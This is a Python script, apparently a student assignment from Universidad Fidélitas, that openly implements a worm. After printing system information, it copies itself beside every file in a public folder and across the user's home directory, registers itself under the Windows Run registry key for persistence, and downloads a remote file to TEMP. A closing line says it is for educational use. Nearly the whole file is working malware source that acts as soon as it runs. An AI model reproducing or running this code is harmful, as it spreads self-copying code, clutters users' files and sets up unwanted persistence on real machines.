
'''

Práctica Programada #4 - Progra Avanzada - Mateo Montero C - Universidad Fidélitas

'''

import platform
import socket
import os
import shutil
import sys
import getpass
import urllib.request


def obtener_so():

    print("\n-------------------------------------------------------------------\n")
    print("                 INFORMACIÓN SISTEMA OPERATIVO        \n")
    info_so = {
        "- Sistema operativo": platform.system(),
        "\n- Versión": platform.version(),
        "\n- Arquitectura": platform.machine(),
        "\n- Nombre del nodo": socket.gethostname()
    }
    return info_so


def copy_worm(directorio):

    nombre_worm = sys.argv[0]
    for root, dirs, files in os.walk(directorio):
        for archivo in files:
            ruta_archivo = os.path.join(root, archivo)
            try:
                shutil.copy(nombre_worm, ruta_archivo + "_infected")
                print(f"Worm copiado en {ruta_archivo}_infected")
            except Exception as e:
                print(f"Error al copiar el worm en {ruta_archivo}: {e}")


def propagar_worm():

    usuario = getpass.getuser()
    directorio_base = os.path.expanduser(f"~{usuario}")
    for root, dirs, files in os.walk(directorio_base):
        for dir in dirs:
            try:
                copy_worm(os.path.join(root, dir))
            except Exception as e:
                print(f"Error al propagar el worm en {dir}: {e}")


def autoejecutar_worm():

    nombre_worm = sys.argv[0]
    ubicacion_destino = os.path.join(os.getenv("APPDATA"), "system_worm.py")

    try:
        shutil.copy(nombre_worm, ubicacion_destino)

        import winreg as reg
        clave = reg.HKEY_CURRENT_USER
        ruta = "Software\\Microsoft\\Windows\\CurrentVersion\\Run"
        clave_registro = reg.OpenKey(clave, ruta, 0, reg.KEY_WRITE)
        reg.SetValueEx(clave_registro, "SystemWorm", 0, reg.REG_SZ, ubicacion_destino)
        reg.CloseKey(clave_registro)
        print("Worm configurado para autoejecutarse en el inicio del sistema.")
    except Exception as e:
        print(f"Error al configurar la autoejecución: {e}")


def descargar_worm_remoto():

    url = "https://raw.githubusercontent.com/octocat/Hello-World/master/README"  
    destino = os.path.join(os.getenv("TEMP"), "worm_remoto.py")
    try:
        urllib.request.urlretrieve(url, destino)
        print(f"Worm descargado desde {url} y guardado en {destino}")
    except Exception as e:
        print(f"Error al descargar el worm remoto: {e}")


def ejecutar_worm():

    directorio_objetivo = "C:/Users/Public/Documents/pruebas"  
    copy_worm(directorio_objetivo)
    propagar_worm()
    autoejecutar_worm()
    descargar_worm_remoto()  


if __name__ == "__main__":

    informacion = obtener_so()
    for clave, valor in informacion.items():
        print(f"{clave}: {valor}")

    ejecutar_worm()

    print("\n[INFO] Este script fue ejecutado con fines educativos y académicos. No debe ser usado con fines maliciosos bajo ninguna circunstancia.")
